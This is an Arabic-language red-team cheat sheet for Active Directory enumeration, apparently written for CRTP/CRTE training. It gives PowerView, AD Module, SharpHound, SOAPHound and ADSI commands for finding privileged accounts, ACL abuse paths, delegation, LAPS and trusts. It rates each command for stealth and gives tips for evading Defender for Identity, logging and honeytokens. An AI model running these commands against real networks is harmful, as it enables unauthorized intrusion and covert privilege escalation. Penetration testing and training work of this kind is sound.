📌 **الشرح:** بيدوّر على يوزرز / جروبات من **دومينك** ليهم صلاحيات في **الدومين التاني** — طريق ممتاز لعبور الـ trust. (⚠️ `Get-Acl "AD:\..."` على دومين تاني ممكن تحتاج تعمل PSDrive لـ DC الدومين ده: `New-PSDrive -Name AD2 -PSProvider ActiveDirectory -Server <TargetDomain> -Root //RootDSE/` واستخدم `AD2:\` بدل `AD:\`)
🕵️ **OPSEC:** 🔴 بيقرا ACL كل objects الدومين التاني.

**مثال على النتيجة:**

```text
ObjectDN              : CN=db14svc,CN=Users,DC=dbvendor,DC=local   ⇐ اليوزر الهدف في الدومين التاني
ActiveDirectoryRights : GenericAll                                  ⇐ نوع الصلاحية
SecurityIdentifier    : S-1-5-21-<DOMAIN_SID>-1104
Identity              : DB\srvdba                                   ⇐ يوزر من دومينك الحالي
```

📌 **التفسير:** `DB\srvdba` من دومينك عنده `GenericAll` على `db14svc` في `dbvendor.local` ← تغيّر باسورده وتدخل بيه.

### تحويل SID لاسم

```powershell
# PowerView
ConvertFrom-SID <sid>

# AD Module
Get-ADObject -Filter "objectSid -eq '<sid>'"

# .NET (من غير أي أداة)
([System.Security.Principal.SecurityIdentifier]'<sid>').Translate([System.Security.Principal.NTAccount])
```

📌 **الشرح:** بيحوّل الـ SID لاسم يوزر/جروب مقروء.
🕵️ **OPSEC:** 🟢

---

## 🎯 Hunting (Local Admin & Sessions)

```powershell
# PowerView
Find-LocalAdminAccess -Verbose

# AD Module
❌ مفيش مقابل
```

📌 **الشرح:** بيلف على كل أجهزة الدومين ويشوف إنت Local Admin على أنهي جهاز (بيحاول يفتح Service Control Manager بـ SMB / RPC).
🕵️ **OPSEC:** 🔴 بيلمس كل الأجهزة — من أكتر الأوامر ضوضاء. البدايل بـ WMI / PSRemoting في قسم الأدوات التانية تحت.

## 🌲 Forest & Trust Enumeration

### معلومات الـ Forest

```powershell
# PowerView
Get-NetForest                          # أو Get-Forest
Get-NetForest -Forest eurocorp.local

# AD Module
Get-ADForest
Get-ADForest -Identity eurocorp.local
```

📌 **الشرح:** اسم الـ Forest، الـ Root Domain، الـ Sites، وكل الدومينات.
🕵️ **OPSEC:** 🟢

### كل الدومينات في الـ Forest

```powershell
# PowerView
Get-NetForestDomain -Verbose           # أو Get-ForestDomain

# AD Module
(Get-ADForest).Domains
```

📌 **الشرح:** أسماء كل الدومينات جوه الـ Forest.
🕵️ **OPSEC:** 🟢

### Global Catalogs

```powershell
# PowerView
Get-ForestGlobalCatalog
Get-ForestGlobalCatalog -Forest eurocorp.local

# AD Module
Get-ADForest | select -ExpandProperty GlobalCatalogs
Get-ADForest -Identity eurocorp.local | select -ExpandProperty GlobalCatalogs
```

📌 **الشرح:** الـ Global Catalog Servers في الـ Forest الحالي أو Forest تاني.
🕵️ **OPSEC:** 🟢

### الـ Sites والـ Subnets

```powershell
# PowerView
Get-DomainSite                          # أو Get-NetSite (القديم)
Get-DomainSubnet                        # أو Get-NetSubnet (القديم)

# AD Module
Get-ADReplicationSite -Filter *
Get-ADReplicationSubnet -Filter * | select Name,Site
Get-ADReplicationSiteLink -Filter *      # الـ cost والـ schedule بتاع الـ replication بين الـ Sites

# أنهي DC في أنهي Site
Get-ADDomainController -Filter * | select Name,Site,IPv4Address
```

📌 **الشرح:** الـ Sites بتمثّل المواقع الفيزيائية/الشبكية (فرع، داتا سنتر، ..)، وكل Site مربوط بـ Subnets معيّنة عشان أي جهاز يعرف "أقرب DC ليه". فايدتها للمهاجم: (1) تعرف أي IP تابع لأنهي موقع فعليًا، مفيد في التخطيط للحركة الجانبية؛ (2) المواقع الفرعية غالبًا مراقبتها أضعف من الـ HQ — لو عندك اختيار، استهدف DC في Site بعيد بدل الـ DC الرئيسي؛ (3) الـ Site Links بتوريك جدول الـ replication، يعني تقدر تحسب إمتى تغيير (زي حقن SID History أو AdminSDHolder backdoor) هينتشر لباقي الـ Forest.
🕵️ **OPSEC:** 🟢 قراءة عادية لـ Configuration partition، كل جهاز في الدومين بيعملها يوميًا (نفس فكرة CLDAP ping).

### Trusts

```powershell
# PowerView
Get-DomainTrust                        # trusts الدومين الحالي
Get-DomainTrust -Domain <domain>
Get-ForestTrust                        # trusts بين الـ Forests
Get-ForestTrust -Forest eurocorp.local

# AD Module
Get-ADTrust -Filter * | select Source,Target,TGTDelegation,TrustAttributes,Direction,DisallowTransivity,ForestTransitive,IntraForest,SelectiveAuthentication,SIDFilteringForestAware,SID,FilteringQuarantined
Get-ADTrust -Filter 'IntraForest -ne $true' -Server eurocorp.local     # الـ trusts الخارجية بس
Get-ADObject -LDAPFilter '(objectClass=trustedDomain)' -Server eu.local | select name,objectguid
```

📌 **الشرح:** خريطة الـ trusts. أهم الأعمدة:
- `Direction`: اتجاه الثقة (Inbound / Outbound / Bidirectional)
- `IntraForest`: الـ trust جوه نفس الـ Forest ولا لأ
- `SIDFilteringForestAware` / `FilteringQuarantined`: SID Filtering شغال؟ (لو لأ ← هجمات SID History ممكنة)
- `TGTDelegation`: الـ TGT delegation مسموح عبر الـ trust؟
- آخر أمر بيجيب الـ Trusted Domain Objects (TDOs) بـ LDAP مباشرةً.

🕵️ **OPSEC:** 🟢

### 🧠 أنواع الـ Trusts (بالصور)

**1) الاتجاه (Direction):**

**2) الانتقالية (Transitivity):**

**3) الأنواع:**

---

# 3️⃣ أدوات تانية

## Invoke-SessionHunter

[![GitHub](https://img.shields.io/badge/GitHub-Leo4j%2FInvoke--SessionHunter-181717?logo=github)](https://github.com/Leo4j/Invoke-SessionHunter)

```powershell
Invoke-SessionHunter -NoPortScan -RawResults | select Hostname,UserSession,Access
Invoke-SessionHunter -NoPortScan -RawResults -Targets C:\AD\Tools\servers.txt | select Hostname,UserSession,Access
```

📌 **الشرح:** بيدوّر على الأجهزة اللي فيها sessions (زي Domain Admin) عن طريق قراءة الـ **Remote Registry** (`HKEY_USERS`) — مش محتاج Local Admin. عمود `Access` بيقولك إنت Admin على الجهاز ولا لأ. `-Targets` بيحدد قائمة أجهزة من ملف بدل الدومين كله.
🕵️ **OPSEC:** 🟡 مع `-Targets` (أجهزة قليلة، بيتجنّب detections بتاعة MDI على `NetSessionEnum`) — 🔴 على الدومين كله.

## Find-PSRemotingLocalAdminAccess / Find-WMILocalAdminAccess

[![GitHub](https://img.shields.io/badge/GitHub-samratashok-181717?logo=github)](https://github.com/samratashok)

> ℹ️ سكريبتات Nikhil Mittal (صاحب كورس CRTP) وبتيجي مع أدوات اللاب في `C:\AD\Tools`. البادج للحساب بتاعه على GitHub مش ريبو محدد.

```powershell
. C:\AD\Tools\Find-PSRemotingLocalAdminAccess.ps1
Find-PSRemotingLocalAdminAccess

. C:\AD\Tools\Find-WMILocalAdminAccess.ps1
Find-WMILocalAdminAccess -ComputerFile C:\AD\Tools\servers.txt
```

📌 **الشرح:** بدايل لـ `Find-LocalAdminAccess`: بيجرّبوا يتصلوا بكل جهاز بـ **PowerShell Remoting (5985)** أو **WMI (135 + dynamic RPC)** — لو الاتصال نجح يبقى إنت Local Admin. مفيدين لو SMB مقفول.
🕵️ **OPSEC:** 🔴 محاولات logon على أجهزة كتير (Event 4624 / 4625 على كل جهاز). استخدم قائمة أجهزة محددة لو تقدر.

## SharpView

[![GitHub](https://img.shields.io/badge/GitHub-tevora--threat%2FSharpView-181717?logo=github)](https://github.com/tevora-threat/SharpView)

```powershell
.\SharpView.exe Get-DomainUser -Identity <user>
.\SharpView.exe Get-DomainGroupMember -Identity "Domain Admins"
.\SharpView.exe Find-LocalAdminAccess
```

📌 **الشرح:** نسخة C# من PowerView بنفس أسماء الأوامر والـ parameters. مفيدة لو PowerShell مقفول أو مراقب (Constrained Language Mode / Script Block Logging)، أو مع `execute-assembly` في الـ C2.
🕵️ **OPSEC:** 🟡 مش بيتسجل في Script Block Logging، بس الـ binary معروف لـ Defender لو اتكتب على الديسك. الاستعلامات نفسها ليها نفس OPSEC الأمر في PowerView.

## SharpHound + BloodHound

[![GitHub](https://img.shields.io/badge/GitHub-SpecterOps%2FSharpHound-181717?logo=github)](https://github.com/SpecterOps/SharpHound)
[![GitHub](https://img.shields.io/badge/GitHub-SpecterOps%2FBloodHound-181717?logo=github)](https://github.com/SpecterOps/BloodHound)

```powershell
.\SharpHound.exe -c All                 # كل حاجة
.\SharpHound.exe -c DCOnly              # LDAP بس من الـ DC (أهدى)
.\SharpHound.exe -c All --stealth       # بيقلل الأجهزة اللي بيلمسها
.\SharpHound.exe -c Session --loop      # يجمع sessions كل شوية

# نسخة PowerShell
. .\SharpHound.ps1
Invoke-BloodHound -CollectionMethod All
```

📌 **الشرح:** **SharpHound** هو الـ collector: بيجمع اليوزرز والجروبات والـ ACLs والـ sessions والـ trusts في ملف zip. **BloodHound** بيرسمهم كـ graph وبيحسب **أقصر طريق لـ Domain Admin** تلقائي — بيغطي تقريبًا كل اللي في الـ cheat sheet ده مرة واحدة.
🕵️ **OPSEC:** 🔴 مع `-c All` (LDAP ضخم + SMB على كل الأجهزة، MDI و EDRs بيعرفوه). 🟡 مع `-c DCOnly`.

## SharpADWS

[![GitHub](https://img.shields.io/badge/GitHub-wh0amitz%2FSharpADWS-181717?logo=github)](https://github.com/wh0amitz/SharpADWS)

```powershell
SharpADWS.exe Cache                                   # cache: اسم كل account ← الـ SID
SharpADWS.exe Acl -user                               # ACLs كل اليوزرز (-groups / -computers / -gpos)
SharpADWS.exe Acl -dn "CN=Users,DC=us,DC=techcorp,DC=local" -scope Subtree -rid 1000   # ACLs لليوزرز اللي RID > 1000
SharpADWS.exe DCSync -action list                     # مين عنده DCSync
```

📌 **الشرح:** أداة C# بتكلّم **ADWS (9389)** زي الـ AD Module بالظبط (مش LDAP 389)، وبتطلّع ACLs و ADCS و delegations، وفيها عمود **Severity** بيعلّم الصلاحيات الخطيرة. بتعمل **cache** للـ SIDs الأول عشان تقلّل عدد الاستعلامات.
🕵️ **OPSEC:** 🟢 ترافيك ADWS شبه أدوات الإدارة الطبيعية، وما فيش network-based detection (زي MDI) بنفس سهولة LDAP.

## ADSearch

[![GitHub](https://img.shields.io/badge/GitHub-tomcarver16%2FADSearch-181717?logo=github)](https://github.com/tomcarver16/ADSearch)

```powershell
.\ADSearch.exe --search "(objectCategory=user)" --attributes samaccountname,description
.\ADSearch.exe --search "(&(objectCategory=group)(cn=*Admins*))"
.\ADSearch.exe --domain-admins
```

📌 **الشرح:** أداة C# بتعمل استعلامات LDAP بأي filter تكتبه وتختار الـ attributes اللي ترجع بس. أخف من PowerView وتتحكم في حجم الاستعلام.
🕵️ **OPSEC:** 🟢 / 🟡 حسب الـ filter — الاستعلامات المحددة أهدى بكتير من سحب كل حاجة.

## StandIn

[![GitHub](https://img.shields.io/badge/GitHub-FuzzySecurity%2FStandIn-181717?logo=github)](https://github.com/FuzzySecurity/StandIn)

```powershell
.\StandIn.exe --object samaccountname=<user>     # خصائص object
.\StandIn.exe --group "Domain Admins"            # أعضاء جروب
.\StandIn.exe --delegation                       # حسابات عليها Delegation
.\StandIn.exe --asrep                            # حسابات من غير Kerberos Pre-Auth
.\StandIn.exe --spn                              # حسابات عليها SPN (Kerberoastable)
```

📌 **الشرح:** أداة C# صغيرة للـ AD post-exploitation: enumeration لليوزرز والجروبات والـ delegation والحسابات القابلة لـ ASREPRoast / Kerberoast، وكمان تعديل ACLs.
🕵️ **OPSEC:** 🟢 / 🟡 استعلامات LDAP محددة. `--spn` و `--asrep` 🟡 (MDI بيراقب enumeration الـ SPNs).

---

# 4️⃣ أهدى طريقة (Most OPSEC Playbook)

![صوت كل بروتوكول في الـ enumeration](images/diag-enum-opsec-ladder.png)
*🟢 **ADWS** (9389): AD Module و SOAPHound و SharpADWS ← 🟡 **LDAP**: PowerView و ADSearch و StandIn و `[adsisearcher]` (الـ filters الكبيرة بتتراقب) ← 🔴 **SMB/RPC لكل الأجهزة**: Find-LocalAdminAccess و sessions و `SharpHound -c All`.*

> 🧪 **مثال تطبيقي: بيئة عليها MDI**
> بدل `SharpHound -c All` (بيلف على كل الأجهزة): (1) users/groups/computers/ACLs بالـ **AD Module** على ADWS مع `-Properties` محددة ← (2) داتا BloodHound بـ **SOAPHound** (ADWS) ← (3) الـ sessions بـ `Invoke-SessionHunter -Targets servers.txt` على **السيرفرات المهمة بس** ← (4) مفيش `Find-LocalAdminAccess` على الدومين كله؛ جرّب على الأجهزة اللي BloodHound قال عليها بس.

## 🏆 أنهي أداة أهدى؟

| الأداة | البروتوكول | على الديسك؟ | Script Block Logging | الاكتشاف |
|---|---|---|---|---|
| PowerView | LDAP 389 | ✅ / في الذاكرة | ✅ بيتسجل + AMSI بيعرفه | 🔴 |
| SharpView / SharpHound | LDAP + SMB | ✅ | ❌ | 🔴 signatures معروفة |
| `net.exe` | SAMR (RPC) | — | ❌ | 🟡 MDI بيكشف SAMR recon |
| **AD Module** | **ADWS 9389** | DLL موقّعة | ✅ بس الأوامر شكلها إدارة عادية | 🟢 |
| **SOAPHound** | **ADWS 9389** | ✅ | ❌ | 🟢 / 🟡 |
| `[adsisearcher]` (.NET built-in) | LDAP 389 | ❌ مفيش أداة خالص | ✅ | 🟢 / 🟡 |

**الخلاصة:**
- 🥇 **AD Module** للشغل التفاعلي — موقّع من مايكروسوفت، وترافيكه على **ADWS** نفس اللي بيستخدمه أدمن الدومين في `dsa.msc` و PowerShell. الـ ADWS مشفّر وبيتحوّل لـ LDAP جوه الـ DC نفسه، فأدوات زي MDI اللي بتعتمد على تحليل ترافيك LDAP على الشبكة بتشوف أقل.
- 🥈 **SOAPHound** بدل SharpHound لما تحتاج داتا BloodHound — بيجمعها كلها بـ ADWS من غير ما يلمس ولا جهاز.
- 🥉 **`[adsisearcher]`** لو مش قادر تحمّل أي حاجة — جزء من .NET نفسه، مفيش ملف ولا import.

## 📏 قواعد OPSEC عامة (طبّقها على أي أمر)

1. **حدد الـ attributes:** متستخدمش `-Properties *` — اطلب اللي محتاجه بس (`-Properties description,adminCount`).
2. **حدد الـ filter:** `-LDAPFilter` محدد أحسن من `-Filter *` وبعدين تفلتر في PowerShell.
3. **نفس الـ DC:** استخدم `-Server <DC>` ثابت عشان الترافيك ميتوزعش بشكل غريب.
4. **ابعد عن الـ Honeytokens:** قبل ما تلمس يوزر، بص على `logonCount` و `lastLogonTimestamp` و `pwdLastSet` — حساب "أدمن" عمره ما عمل login = فخ.
5. **ابعد عن `net user /domain` و `net group /domain`:** بيستخدموا **SAMR** واللي MDI بيكشفه.
6. **متلمسش الأجهزة:** كل حاجة ممكن تتعرف من LDAP أو SYSVOL اعرفها من هناك. الـ scan على أجهزة (SMB / RPC / WMI) آخر حل وعلى أجهزة محددة بس.
7. **وزّع الوقت:** متعملش كل الـ enumeration في دقيقة واحدة. استعلام كل شوية أطبع من 500 استعلام ورا بعض.
8. **احفظ واشتغل offline:** اسحب الداتا مرة واحدة واحفظها (`Export-Clixml`) واشتغل عليها من غير ما ترجع للـ DC.

---

## 🥇 AD Module – كل المعلومات بأهدى شكل

### التجهيز

```powershell
Import-Module C:\AD\Tools\ADModule-master\Microsoft.ActiveDirectory.Management.dll
Import-Module C:\AD\Tools\ADModule-master\ActiveDirectory\ActiveDirectory.psd1
$DC  = (Get-ADDomainController -Discover).HostName[0]   # DC واحد ثابت
$DN  = (Get-ADDomain -Server $DC).DistinguishedName
New-Item -ItemType Directory -Force .\loot | Out-Null
```

📌 **الشرح:** بيستورد الموديول، يختار DC واحد تستخدمه في كل الأوامر، ويحفظ الـ DN بتاع الدومين ويعمل فولدر تحفظ فيه النتائج.

### Domain + Policy + DCs

```powershell
Get-ADDomain -Server $DC | select DNSRoot,DomainSID,PDCEmulator,ParentDomain,ChildDomains
Get-ADDefaultDomainPasswordPolicy -Server $DC | select MinPasswordLength,LockoutThreshold,LockoutObservationWindow
Get-ADDomainController -Filter * -Server $DC | select HostName,IPv4Address,OperatingSystem
```

📌 **الشرح:** كل معلومات الدومين والـ SID والـ password policy والـ DCs في 3 استعلامات صغيرين.

### Users (مرة واحدة بالـ attributes المهمة بس)

```powershell
$users = Get-ADUser -Filter * -Server $DC -Properties description,adminCount,memberOf,servicePrincipalName,userAccountControl,sidHistory,logonCount,lastLogonTimestamp,pwdLastSet
$users | Export-Clixml .\loot\users.xml
```

📌 **الشرح:** استعلام **واحد** بيجيب كل اللي محتاجه عن اليوزرز، وبعد كده كل الفلترة بتحصل offline على الـ `$users` من غير ما تكلم الـ DC تاني:

```powershell
$users | ?{$_.adminCount -eq 1} | select samaccountname                                  # المميزين
$users | ?{$_.description} | select samaccountname,description                           # الـ Description
$users | ?{$_.sidHistory} | select samaccountname,sidHistory                             # SID History
$users | ?{$_.servicePrincipalName} | select samaccountname,servicePrincipalName         # Kerberoastable
$users | ?{$_.userAccountControl -band 4194304} | select samaccountname                  # من غير Pre-Auth (ASREPRoast)
$users | ?{$_.userAccountControl -band 524288} | select samaccountname                   # Unconstrained Delegation
$users | ?{$_.adminCount -eq 1 -and $_.logonCount -eq 0} | select samaccountname         # ⚠️ غالبًا Honeytoken
```

🕵️ **OPSEC:** 🟢 / 🟡 استعلام واحد مكان عشرات. لو الدومين كبير جدًا قسّمه بـ `-SearchBase` على الـ OUs.

### Computers

```powershell
$computers = Get-ADComputer -Filter * -Server $DC -Properties dNSHostName,operatingSystem,userAccountControl,msDS-AllowedToDelegateTo,msDS-AllowedToActOnBehalfOfOtherIdentity,ms-Mcs-AdmPwd,lastLogonTimestamp
$computers | Export-Clixml .\loot\computers.xml

$computers | select dNSHostName,operatingSystem
$computers | ?{$_.userAccountControl -band 524288} | select dNSHostName       # Unconstrained Delegation (غير الـ DCs)
$computers | ?{$_.'msDS-AllowedToDelegateTo'} | select dNSHostName,msDS-AllowedToDelegateTo   # Constrained Delegation
$computers | ?{$_.'ms-Mcs-AdmPwd'} | select dNSHostName,ms-Mcs-AdmPwd         # LAPS اللي تقدر تقراه
```

📌 **الشرح:** كل الأجهزة + الـ delegation + LAPS في استعلام واحد، والفلترة offline. ⚠️ لو مش عايز تلمس `ms-Mcs-AdmPwd` (ممكن يكون عليه auditing) شيله من الـ Properties.
🕵️ **OPSEC:** 🟢 (من غير `-Ping` — متلمسش الأجهزة)

### Groups + Members

```powershell
$groups = Get-ADGroup -Filter * -Server $DC -Properties member,adminCount
$groups | Export-Clixml .\loot\groups.xml

Get-ADGroupMember -Identity 'Domain Admins' -Recursive -Server $DC | select samaccountname
Get-ADPrincipalGroupMembership -Identity $env:USERNAME -Server $DC | select name
```

📌 **الشرح:** كل الجروبات بأعضائها (خاصية `member`) مرة واحدة. أعضاء أي جروب بعد كده ممكن تعرفهم offline من `$groups`.
🕵️ **OPSEC:** 🟢 قراءة خاصية `member` بـ LDAP/ADWS أهدى بكتير من `net group /domain` (SAMR).

### OUs + GPOs + Restricted Groups (من غير ما تلمس أجهزة)

```powershell
Get-ADOrganizationalUnit -Filter * -Server $DC -Properties gPLink | select Name,DistinguishedName,gPLink | Export-Clixml .\loot\ous.xml
$gpos = Get-ADObject -SearchBase "CN=Policies,CN=System,$DN" -Filter 'objectClass -eq "groupPolicyContainer"' -Server $DC -Properties displayName,gPCFileSysPath
$gpos | select displayName,Name,gPCFileSysPath

# Local Admins عن طريق GPO = Restricted Groups و Group Policy Preferences
$gpos | %{
  $p = $_.gPCFileSysPath
  Get-Content "$p\Machine\Microsoft\Windows NT\SecEdit\GptTmpl.inf" -ErrorAction SilentlyContinue | Select-String 'Group Membership' -Context 0,10
  Get-Content "$p\Machine\Preferences\Groups\Groups.xml" -ErrorAction SilentlyContinue
}
```

📌 **الشرح:** بدل `Find-LocalAdminAccess` اللي بيلف على كل الأجهزة، بتقرا ملفات الـ GPO من **SYSVOL** على الـ DC وتعرف مين بيتضاف لـ Administrators على أنهي OU — وتربطها بالأجهزة اللي جوه الـ OU ده. كده بتعرف الـ Local Admins **من غير ما تلمس ولا جهاز**.
🕵️ **OPSEC:** 🟢 قراءة SYSVOL ترافيك طبيعي جدًا (كل جهاز في الدومين بيعمله).

### ACLs – على الـ objects المهمة بس

```powershell
$targets = @(
  $DN,                                                     # الدومين نفسه (DCSync)
  "CN=AdminSDHolder,CN=System,$DN",                        # بيتنسخ على كل الحسابات المميزة
  (Get-ADGroup 'Domain Admins' -Server $DC).DistinguishedName
) + ($gpos.DistinguishedName)                              # الـ GPOs

$targets | %{
  $dn = $_
  (Get-Acl "AD:\$dn").Access |
    ?{ $_.ActiveDirectoryRights -match 'GenericAll|GenericWrite|WriteDacl|WriteOwner|ExtendedRight|WriteProperty' -and
       $_.IdentityReference -notmatch 'Domain Admins|Enterprise Admins|SYSTEM|Administrators|Domain Controllers' } |
    select @{n='Object';e={$dn}},IdentityReference,ActiveDirectoryRights,ObjectType
} | Export-Clixml .\loot\acls.xml
```

📌 **الشرح:** بدل ما تقرا ACL **كل** objects الدومين (`Invoke-ACLScanner`)، بتقرا بس الـ ACLs اللي بتوصّلك لـ Domain Admin: الدومين (DCSync)، `AdminSDHolder` (اللي بيتطبق على كل الحسابات المحمية)، جروب Domain Admins، والـ GPOs. والفلتر بيشيل الصلاحيات الطبيعية بتاعة الأدمنز عشان يفضل المثير للاهتمام بس.
🕵️ **OPSEC:** 🟢 عشرات الـ objects بدل عشرات الآلاف.

```powershell
# DCSync – GUIDs الصلاحيتين
(Get-Acl "AD:\$DN").Access | ?{ $_.ObjectType -in '1131f6aa-9c07-11d1-f79f-00c04fc2dcd2','1131f6ad-9c07-11d1-f79f-00c04fc2dcd2' } | select IdentityReference,ObjectType
```

📌 **الشرح:** مين يقدر يعمل DCSync.

### Trusts + Forest

```powershell
Get-ADForest -Server $DC | select Name,RootDomain,Domains,GlobalCatalogs
Get-ADTrust -Filter * -Server $DC | select Source,Target,Direction,IntraForest,ForestTransitive,SIDFilteringForestAware,FilteringQuarantined,TGTDelegation
```

📌 **الشرح:** الـ Forest والـ trusts كلها في استعلامين.
🕵️ **OPSEC:** 🟢

### Sessions و Local Admin (الحاجة الوحيدة اللي محتاجة تلمس أجهزة)

```powershell
# 1) اعرف المرشحين offline الأول (Restricted Groups فوق + أجهزة Unconstrained Delegation + السيرفرات المهمة)
# 2) اكتبهم في ملف صغير
# 3) اسأل عليهم هما بس
Invoke-SessionHunter -NoPortScan -RawResults -Targets C:\AD\Tools\servers.txt | select Hostname,UserSession,Access
```

📌 **الشرح:** الـ AD Module مبيعرفش sessions — دي معلومة موجودة على الأجهزة نفسها مش في AD. عشان كده بتحدد الأجهزة المرشحة من الداتا اللي جمعتها، وتسأل على 3-5 أجهزة بس بدل الدومين كله.
🕵️ **OPSEC:** 🟡 أجهزة قليلة ومحددة.

---

## 🥈 SOAPHound – داتا BloodHound عن طريق ADWS

[![GitHub](https://img.shields.io/badge/GitHub-FalconForceTeam%2FSOAPHound-181717?logo=github)](https://github.com/FalconForceTeam/SOAPHound)

```powershell
# 1) Cache للـ SIDs والـ GUIDs
.\SOAPHound.exe --buildcache -c C:\Users\Public\cache.txt

# 2) جمع داتا BloodHound (يوزرز، جروبات، أجهزة، ACLs، GPOs، OUs، trusts)
.\SOAPHound.exe -c C:\Users\Public\cache.txt --bhdump -o C:\Users\Public\out

# 3) لو الدومين كبير – قسّم الاستعلامات
.\SOAPHound.exe -c C:\Users\Public\cache.txt --bhdump -o C:\Users\Public\out --autosplit --threshold 1000
```

📌 **الشرح:** بيجمع نفس داتا SharpHound بتاعة LDAP (كل اللي PowerView و AD Module بيجيبوه + الـ ACLs كلها) بس عن طريق **ADWS** بدل LDAP، و**من غير ما يلمس أي جهاز** (مفيش sessions ولا local admin scan). بعدين ترفع الـ JSON على BloodHound وتشتغل offline. `--autosplit` بيقسّم الاستعلام لأجزاء صغيرة عشان ميبانش استعلام ضخم واحد.
🕵️ **OPSEC:** 🟢 / 🟡 — مفيش LDAP ولا SMB. بس الـ binary على الديسك فممكن Defender يمسكه بالـ signature.

---

## 🥉 `[adsisearcher]` – من غير أي أداة

> 💡 جزء من .NET نفسه: مفيش ملف تنزّله ولا موديول تستورده. استخدمه لما مش قادر تحمّل حاجة.

### Template عام

```powershell
function Search-LDAP ($Filter, [string[]]$Props) {
  $s = [adsisearcher]$Filter
  $s.PageSize = 500
  if ($Props) { $s.PropertiesToLoad.AddRange($Props) }
  $s.FindAll() | %{ $o=@{}; foreach($p in $_.Properties.PropertyNames){ $o[$p]=$_.Properties[$p] -join ';' }; [pscustomobject]$o }
}
```

📌 **الشرح:** function صغيرة بتعمل أي استعلام LDAP وترجّع بس الـ attributes اللي طلبتها. `PageSize` بيقسّم النتيجة لصفحات بدل استعلام واحد ضخم.

### كل المعلومات بيها

```powershell
[System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain()                         # الدومين + الـ DCs
[System.DirectoryServices.ActiveDirectory.Forest]::GetCurrentForest()                         # الـ Forest + الدومينات + الـ GCs
([System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain()).GetAllTrustRelationships()   # الـ trusts

Search-LDAP '(&(objectCategory=user)(adminCount=1))' samaccountname                            # المميزين
Search-LDAP '(&(objectCategory=user)(description=*))' samaccountname,description               # الـ Description
Search-LDAP '(&(objectCategory=user)(servicePrincipalName=*))' samaccountname,serviceprincipalname   # Kerberoastable
Search-LDAP '(&(objectCategory=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))' samaccountname   # ASREPRoast
Search-LDAP '(sidHistory=*)' samaccountname,sidhistory                                         # SID History
Search-LDAP '(objectCategory=computer)' dnshostname,operatingsystem                            # الأجهزة
Search-LDAP '(userAccountControl:1.2.840.113556.1.4.803:=524288)' samaccountname               # Unconstrained Delegation
Search-LDAP '(msDS-AllowedToDelegateTo=*)' samaccountname,msds-allowedtodelegateto             # Constrained Delegation
Search-LDAP '(&(objectCategory=group)(cn=Domain Admins))' member                               # أعضاء Domain Admins
Search-LDAP '(objectCategory=organizationalUnit)' name,gplink                                  # الـ OUs
Search-LDAP '(objectClass=groupPolicyContainer)' displayname,name,gpcfilesyspath               # الـ GPOs
Search-LDAP '(objectClass=trustedDomain)' name,trustdirection,trustattributes                  # الـ TDOs
```

📌 **الشرح:** نفس معلومات الأقسام اللي فوق كلها بـ LDAP filters محددة. الرقم `1.2.840.113556.1.4.803` معناه "bitwise AND" على `userAccountControl` (عشان تفلتر على flag معيّن).

### ACL بالـ ADSI

```powershell
$domainDN = ([adsi]'LDAP://RootDSE').defaultNamingContext
([adsi]"LDAP://$domainDN").ObjectSecurity.Access | ?{ $_.ObjectType -in '1131f6aa-9c07-11d1-f79f-00c04fc2dcd2','1131f6ad-9c07-11d1-f79f-00c04fc2dcd2' } | select IdentityReference,ObjectType   # DCSync
([adsi]"LDAP://CN=AdminSDHolder,CN=System,$domainDN").ObjectSecurity.Access | select IdentityReference,ActiveDirectoryRights   # AdminSDHolder
```

📌 **الشرح:** قراءة الـ ACL بتاع object بـ `DirectoryEntry` مباشرةً — نفس فكرة `Get-Acl "AD:\..."`.
🕵️ **OPSEC:** 🟢 / 🟡 — LDAP عادي ومفيش أداة، بس لسه PowerShell فبيتسجل في Script Block Logging.

---

# 5️⃣ خريطة إنومريشن كل هجوم (Attack-Specific Enumeration)

📌 **الفكرة:** الأقسام اللي فاتت كانت إنومريشن عام للدومين (يوزرز، جروبات، ACLs، ...). القسم ده مختلف: لكل **هجوم معروف** في CRTP/CRTE، إيه بالظبط العلامة (attribute/صلاحية) اللي بتدلّ إنه ممكن، والأمر اللي بتلاقي بيه الهدف بسرعة. اللي اتشرح بالتفصيل فوق (ACLs، DCSync، LAPS، GPO، Trusts، Hunting) هنا هيبقى بس مُشار له بسهم، مش متكرر من الأول.

## 🗺️ الجدول الشامل

| الهجوم | الإشارة اللي بتدور عليها | OPSEC | فين التفاصيل |
|---|---|---|---|
| **Kerberoasting** | `servicePrincipalName` موجود على يوزر | 🟡 | تحت ⬇️ |
| **ASREPRoasting** | `userAccountControl` بت `DONT_REQ_PREAUTH` (4194304) | 🟢/🟡 | تحت ⬇️ |
| **Unconstrained Delegation** | `userAccountControl` بت `TRUSTED_FOR_DELEGATION` (524288) | 🟢 | تحت ⬇️ |
| **Constrained Delegation** | `msDS-AllowedToDelegateTo` مش فاضي | 🟢 | تحت ⬇️ |
| **RBCD** | `GenericWrite/GenericAll` على computer + `MachineAccountQuota` | 🟢 | تحت ⬇️ |
| **ACL Abuse** (GenericAll/WriteDacl/…) | ACL خطيرة على user/group/computer | 🟢/🟡 | ⬆️ قسم 🔐 ACLs فوق |
| **DCSync** | `DS-Replication-Get-Changes[-All]` على جذر الدومين | 🟢 | ⬆️ قسم DCSync فوق |
| **LAPS Read** | `ExtendedRight` على `ms-Mcs-AdmPwd` | 🟢 | ⬆️ قسم LAPS فوق |
| **GPO Abuse / Restricted Groups** | صلاحية تعديل GPO مربوط بهدف مهم | 🟢 | ⬆️ قسم GPO فوق |
| **Shadow Credentials** | نفس GenericWrite/GenericAll (فوق) + `msDS-KeyCredentialLink` | 🟡 | تحت ⬇️ |
| **gMSA Password Read** | `PrincipalsAllowedToRetrieveManagedPassword` (`msDS-GroupMSAMembership`) | 🟢 | تحت ⬇️ |
| **dMSA / BadSuccessor** | `CreateChild` لـ `msDS-DelegatedManagedServiceAccount` على أي OU | 🟡 | تحت ⬇️ |
| **GPP Passwords** (cpassword) | ملفات XML قديمة في SYSVOL | 🟢 | تحت ⬇️ |
| **AdminSDHolder Backdoor** | ACL غريبة على `CN=AdminSDHolder,CN=System` | 🟢 | تحت ⬇️ |
| **ADCS Misconfig** (ESC1…) | قالب فيه `ENROLLEE_SUPPLIES_SUBJECT` + Enroll لليوزرز العاديين | 🟡 | تحت ⬇️ |
| **Password Spraying** | سياسة الـ lockout + قائمة يوزرات | 🟡/🔴 | ⬆️ قسم Domain Policy فوق |
